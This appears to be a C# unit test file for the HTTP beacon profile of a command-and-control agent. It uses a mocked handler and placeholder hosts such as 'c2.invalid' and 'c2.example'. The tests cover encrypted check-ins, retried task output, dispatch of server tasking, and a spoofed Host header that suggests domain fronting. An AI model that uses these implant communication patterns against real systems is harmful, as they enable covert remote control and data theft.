using System.Net;
using System.Text;
using System.Text.Json;
using Agent.Crypto;
using Agent.Managers;
using Agent.Profiles;

namespace Agent.Tests.ProfileTests
{
    [TestClass]
    public sealed class HttpProfileMockTests
    {
        private sealed class FakeHttpMessageHandler : HttpMessageHandler
        {
            private readonly Func<HttpRequestMessage, CancellationToken, Task<HttpResponseMessage>> _handler;
            public List<(HttpMethod Method, Uri? Uri, string? Body)> Requests { get; } = new();

            public FakeHttpMessageHandler(Func<HttpRequestMessage, CancellationToken, Task<HttpResponseMessage>> handler)
            {
                _handler = handler;
            }

            protected override async Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken cancellationToken)
            {
                string? body = request.Content is not null
                    ? await request.Content.ReadAsStringAsync(cancellationToken)
                    : null;
                Requests.Add((request.Method, request.RequestUri, body));
                return await _handler(request, cancellationToken);
            }
        }

        private static (HttpProfile Profile, FakeHttpMessageHandler Handler, AgentCrypto Crypto, TestAgentConfig Config, MessageManager Messages)
            CreateHarness(
                Func<HttpRequestMessage, CancellationToken, Task<HttpResponseMessage>> responder,
                int maxAttempts = 10,
                int retryDelayMs = 1)
        {
            var config = new TestAgentConfig { sleep = 0, jitter = 0 };
            var logger = new TestLogger();
            var crypto = new AgentCrypto(config, logger);
            var mm = new MessageManager(logger);
            var handler = new FakeHttpMessageHandler(responder);
            var profile = new HttpProfile(
                config,
                crypto,
                logger,
                mm,
                handler,
                getUrl: "http://c2.invalid/q?index=",
                postUrl: "http://c2.invalid/data",
                maxAttempts: maxAttempts,
                retryDelayMs: retryDelayMs);
            return (profile, handler, crypto, config, mm);
        }

        [TestMethod]
        public async Task Send_SmallPayload_UsesGetWithUrlSafeBase64AndDecryptsResponse()
        {
            // Arrange
            AgentCrypto? cryptoRef = null;
            var (profile, handler, crypto, _, _) = CreateHarness((req, _) =>
            {
                string encodedParam = req.RequestUri!.Query.Split('=', 2)[1];
                string restoredBase64 = encodedParam.Replace("%3D", "=").Replace('-', '+').Replace('_', '/');
                string decryptedRequest = cryptoRef!.Decrypt(restoredBase64);
                Assert.AreEqual("{\"ping\":\"small\"}", decryptedRequest);

                string encryptedReply = cryptoRef.Encrypt("{\"pong\":\"ok\"}");
                return Task.FromResult(new HttpResponseMessage(HttpStatusCode.OK)
                {
                    Content = new StringContent(encryptedReply, Encoding.UTF8, "text/plain")
                });
            });
            cryptoRef = crypto;

            // Act
            string reply = await profile.Send("{\"ping\":\"small\"}");

            // Assert
            Assert.AreEqual("{\"pong\":\"ok\"}", reply);
            Assert.AreEqual(1, handler.Requests.Count);
            Assert.AreEqual(HttpMethod.Get, handler.Requests[0].Method);
            StringAssert.StartsWith(handler.Requests[0].Uri!.ToString(), "http://c2.invalid/q?index=");
            Assert.IsFalse(handler.Requests[0].Uri!.Query.Contains('+'));
            Assert.IsFalse(handler.Requests[0].Uri!.Query.Contains('/'));
        }

        [TestMethod]
        public async Task Send_LargePayloadOver2000Chars_UsesPost()
        {
            // Arrange
            string largePayload = new string('A', 2200);
            AgentCrypto? cryptoRef = null;
            var (profile, handler, crypto, _, _) = CreateHarness(async (req, ct) =>
            {
                string body = await req.Content!.ReadAsStringAsync(ct);
                Assert.AreEqual(largePayload, cryptoRef!.Decrypt(body));

                return new HttpResponseMessage(HttpStatusCode.OK)
                {
                    Content = new StringContent(cryptoRef.Encrypt("{\"ack\":true}"))
                };
            });
            cryptoRef = crypto;

            // Act
            string reply = await profile.Send(largePayload);

            // Assert
            Assert.AreEqual("{\"ack\":true}", reply);
            Assert.AreEqual(1, handler.Requests.Count);
            Assert.AreEqual(HttpMethod.Post, handler.Requests[0].Method);
            Assert.AreEqual("http://c2.invalid/data", handler.Requests[0].Uri!.ToString());
        }

        [TestMethod]
        public async Task Checkin_TransientFailureThenSuccess_RetriesAndReturnsParsedResponse()
        {
            // Arrange
            int calls = 0;
            AgentCrypto? cryptoRef = null;
            var (profile, _, crypto, config, _) = CreateHarness((_, _) =>
            {
                calls++;
                if (calls == 1)
                {
                    return Task.FromResult(new HttpResponseMessage(HttpStatusCode.ServiceUnavailable)
                    {
                        Content = new StringContent(string.Empty)
                    });
                }

                string json = JsonSerializer.Serialize(new CheckinResponse
                {
                    status = "success",
                    action = "checkin",
                    id = "new-callback-id",
                });
                return Task.FromResult(new HttpResponseMessage(HttpStatusCode.OK)
                {
                    Content = new StringContent(cryptoRef!.Encrypt(json))
                });
            });
            cryptoRef = crypto;

            // Act
            CheckinResponse response = await profile.Checkin(new Checkin { action = "checkin", uuid = config.uuid! });

            // Assert
            Assert.AreEqual(2, calls);
            Assert.AreEqual("success", response.status);
            Assert.AreEqual("new-callback-id", response.id);
        }

        [TestMethod]
        public async Task StartBeacon_RetriesPendingPayloadOnFailureAndDispatchesTaskingOnRecovery()
        {
            // Arrange
            int attempt = 0;
            string? firstEncryptedPayload = null;
            string? secondEncryptedPayload = null;
            AgentCrypto? cryptoRef = null;
            HttpProfile? profileRef = null;
            GetTaskingResponse? receivedTasking = null;

            var (profile, _, crypto, _, mm) = CreateHarness((req, _) =>
            {
                attempt++;
                string encoded = req.RequestUri!.Query.Split('=', 2)[1]
                    .Replace("%3D", "=").Replace('-', '+').Replace('_', '/');
                string decrypted = cryptoRef!.Decrypt(encoded);

                if (attempt == 1)
                {
                    firstEncryptedPayload = decrypted;
                    return Task.FromResult(new HttpResponseMessage(HttpStatusCode.InternalServerError)
                    {
                        Content = new StringContent(string.Empty)
                    });
                }

                secondEncryptedPayload = decrypted;
                string responseJson = JsonSerializer.Serialize(new GetTaskingResponse
                {
                    action = "get_tasking",
                    tasks = new List<ServerTask> { new ServerTask { id = "t-99", command = "pwd", parameters = "{}" } },
                });
                return Task.FromResult(new HttpResponseMessage(HttpStatusCode.OK)
                {
                    Content = new StringContent(cryptoRef.Encrypt(responseJson))
                });
            }, maxAttempts: 5);

            cryptoRef = crypto;
            profileRef = profile;
            mm.Write("queued-output", "t-prev", completed: true);
            profile.SetTaskingReceived += (_, args) =>
            {
                receivedTasking = args.tasking_response;
                profileRef.StopBeacon();
            };

            // Act
            await profile.StartBeacon().WaitAsync(TimeSpan.FromSeconds(5));

            // Assert
            Assert.AreEqual(2, attempt);
            Assert.IsNotNull(firstEncryptedPayload);
            Assert.AreEqual(firstEncryptedPayload, secondEncryptedPayload, "Pending payload must be preserved and retried verbatim.");
            StringAssert.Contains(firstEncryptedPayload, "queued-output");
            Assert.IsNotNull(receivedTasking);
            Assert.AreEqual(1, receivedTasking.tasks.Count);
            Assert.AreEqual("t-99", receivedTasking.tasks[0].id);
        }

        [TestMethod]
        public async Task ConfigConstructor_AppliesUrlsAndHeaders()
        {
            // Arrange
            var agentConfig = new TestAgentConfig { sleep = 0, jitter = 0 };
            var logger = new TestLogger();
            var crypto = new AgentCrypto(agentConfig, logger);
            var mm = new MessageManager(logger);
            HttpRequestMessage? captured = null;
            var handler = new FakeHttpMessageHandler((req, _) =>
            {
                captured = req;
                return Task.FromResult(new HttpResponseMessage(HttpStatusCode.OK)
                {
                    Content = new StringContent(crypto.Encrypt("{\"ok\":true}"), Encoding.UTF8, "text/plain"),
                });
            });

            var profileConfig = new HttpProfileConfig
            {
                CallbackHost = "https://c2.example/",
                CallbackPort = 8443,
                GetUri = "api/get",
                QueryPath = "q",
                PostUri = "api/post",
                HostHeader = "cdn.example",
                UserAgent = "CustomAgent/1.0",
                CustomHeaders =
                [
                    new KeyValuePair<string, string>("X-Token", "secret-val"),
                ],
            };

            var profile = new HttpProfile(agentConfig, crypto, logger, mm, profileConfig, handler);

            // Act
            string reply = await profile.Send("{\"ping\":1}");

            // Assert
            Assert.AreEqual("{\"ok\":true}", reply);
            Assert.IsNotNull(captured);
            StringAssert.StartsWith(captured.RequestUri!.ToString(), "https://c2.example:8443/api/get?q=");
            Assert.AreEqual("cdn.example", captured.Headers.Host);
            Assert.AreEqual("CustomAgent/1.0", captured.Headers.UserAgent.ToString());
            Assert.IsTrue(captured.Headers.TryGetValues("X-Token", out IEnumerable<string>? values));
            CollectionAssert.AreEqual(new[] { "secret-val" }, values!.ToArray());
        }
    }
}
